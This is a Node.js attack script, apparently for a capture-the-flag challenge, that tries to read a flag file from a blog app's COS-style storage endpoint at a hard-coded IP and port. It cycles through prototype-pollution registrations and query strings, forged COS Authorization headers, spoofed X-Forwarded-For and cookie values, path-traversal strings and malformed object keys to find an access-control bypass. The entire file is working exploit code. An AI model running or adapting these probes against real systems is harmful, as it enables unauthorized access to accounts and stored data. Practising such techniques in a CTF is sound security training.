import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const P = `/cos/${B}/flag-part2.txt`;
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 50)])[1];
const J = { 'Content-Type': 'application/json' };
const sidOf = r => (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

async function rq(path, opt) {
  for (let i = 0; i < 4; i++) {
    try { return await req(path, opt); } catch { await new Promise(r => setTimeout(r, 100)); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}
const reg = (u, p, extra) => rq('/api/register', { method: 'POST', headers: J, body: JSON.stringify({ username: u, password: p || 'Passw0rd!', ...(extra || {}) }) });
const lg = (u, p) => rq('/api/login', { method: 'POST', headers: J, body: JSON.stringify({ username: u, password: p }) });

console.log('=== 1. prototype-key registration: which yield 409 vs 200 ? ===');
const protoKeys = ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty',
  'isPrototypeOf', 'propertyIsEnumerable', 'toLocaleString', '__defineGetter__', '__defineSetter__',
  '__lookupGetter__', '__lookupSetter__', 'then', 'length', 'name', 'call', 'apply', 'bind'];
for (const k of protoKeys) {
  const r = await reg(k, 'Passw0rd!', { role: 'admin', isAdmin: true });
  const sid = sidOf(r);
  let m = '';
  if (sid) {
    const me = await rq('/api/me', { sid });
    const c = await rq(P, { sid });
    m = ` me=${me.text.replace(/\s/g, '')} cos=${code(c.text)}`;
  }
  console.log(` ${String(r.status).padEnd(4)} ${k.padEnd(22)} ${r.text.slice(0, 46).padEnd(48)}${m}`);
}

console.log('\n=== 2. Node/Express query-parser fingerprint (?__proto__ / array / bracket) ===');
for (const q of ['page_id[]=MQ==', 'page_id[0]=MQ==', '__proto__[role]=admin&page_id=MQ==',
  'constructor[prototype][role]=admin&page_id=MQ==', 'page_id=MQ==&__proto__=x',
  'page_id=MQ==&page_id[]=Mg==', 'page_id[MQ==]=1']) {
  const r = await rq('/api/posts?' + q);
  console.log(` ${String(r.status).padEnd(4)} ${q.padEnd(46)} ${r.text.slice(0, 70)}`);
}

console.log('\n=== 3. login as prototype keys after pollution attempts ===');
for (const [u, p] of [['__proto__', 'Passw0rd!'], ['constructor', 'Passw0rd!'], ['prototype', 'Passw0rd!'],
                      ['__proto__', 'admin'], ['constructor', 'admin']]) {
  const r = await lg(u, p);
  const sid = sidOf(r);
  let m = '';
  if (sid) { m = ' me=' + (await rq('/api/me', { sid })).text; m += ' cos=' + code((await rq(P, { sid })).text); }
  console.log(` ${String(r.status).padEnd(4)} ${u}/${p}`.padEnd(40) + m);
}

console.log('\n=== 4. /cos with COS-style Authorization header (q-ak parsing) ===');
const auths = [
  'q-sign-algorithm=sha1&q-ak=admin&q-sign-time=1;2&q-key-time=1;2&q-header-list=&q-url-param-list=&q-signature=0000',
  'q-sign-algorithm=sha1&q-ak=AKIDadmin&q-sign-time=1;2&q-key-time=1;2&q-header-list=&q-url-param-list=&q-signature=0000',
  'Bearer admin', 'AWS admin:admin', 'COS admin:admin', 'q-ak=admin',
];
for (const a of auths) {
  const r = await rq(P, { headers: { Authorization: a } });
  console.log(` ${String(r.status).padEnd(4)} ${a.slice(0, 50).padEnd(52)} ${code(r.text)}`);
}

console.log('\n=== 5. /cos with misc headers (acl / origin / referer / cookie shapes) ===');
const hdrSets = [
  ['x-cos-acl: public-read', { 'x-cos-acl': 'public-read' }],
  ['x-cos-acl: private', { 'x-cos-acl': 'private' }],
  ['x-cos-grant-full-control: admin', { 'x-cos-grant-full-control': 'admin' }],
  ['Origin: self', { Origin: 'http://110.42.47.164:32073' }],
  ['Referer: admin page', { Referer: 'http://110.42.47.164:32073/#/blog?page_id=MQ==' }],
  ['sid quoted', { Cookie: 'sid="6c9ce5242f680ddd4f93c921952c868a"' }],
  ['sid[]=...', { Cookie: 'sid[]=admin' }],
  ['$Version', { Cookie: '$Version=1; sid=admin' }],
  ['double sid + x-cos', { Cookie: 'sid=admin; sid=6c9ce5242f680ddd4f93c921952c868a' }],
  ['user-agent admin', { 'User-Agent': 'admin' }],
  ['x-forwarded-for 127.0.0.1 + x-real-ip', { 'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1' }],
];
for (const [label, h] of hdrSets) {
  const r = await rq(P, { headers: h });
  console.log(` ${String(r.status).padEnd(4)} ${label.padEnd(34)} ${code(r.text)}  ${r.status === 200 ? r.text : ''}`);
}

console.log('\n=== 6. malformed / extreme keys (error leak?) ===');
const weird = [
  '%00', '%C0%AF', '%FF%FE', '%ED%A0%80', 'a'.repeat(2000), 'a'.repeat(8000),
  '%2e%2e%2f'.repeat(50) + 'flag-part2.txt',
  'flag-part2.txt%2f'.repeat(20),
];
for (const k of weird) {
  const r = await rq(`/cos/${B}/${k}`);
  console.log(` ${String(r.status).padEnd(4)} ${(k.length > 30 ? k.slice(0, 27) + '…' : k).padEnd(32)} ${code(r.text)} ${r.text.length}`);
}

console.log('\n=== 7. GET /cos/<bucket>/flag-part2.txt with trailing dots/slashes on bucket ===');
for (const p of [`/cos/${B}./flag-part2.txt`, `/cos/${B}../flag-part2.txt`, `/cos/${B}%20/flag-part2.txt`,
                 `/cos/${B}\t/flag-part2.txt`, `/cos/${B}?x=1/flag-part2.txt`]) {
  const r = await rq(p);
  console.log(` ${String(r.status).padEnd(4)} ${p.padEnd(56)} ${code(r.text)}`);
}
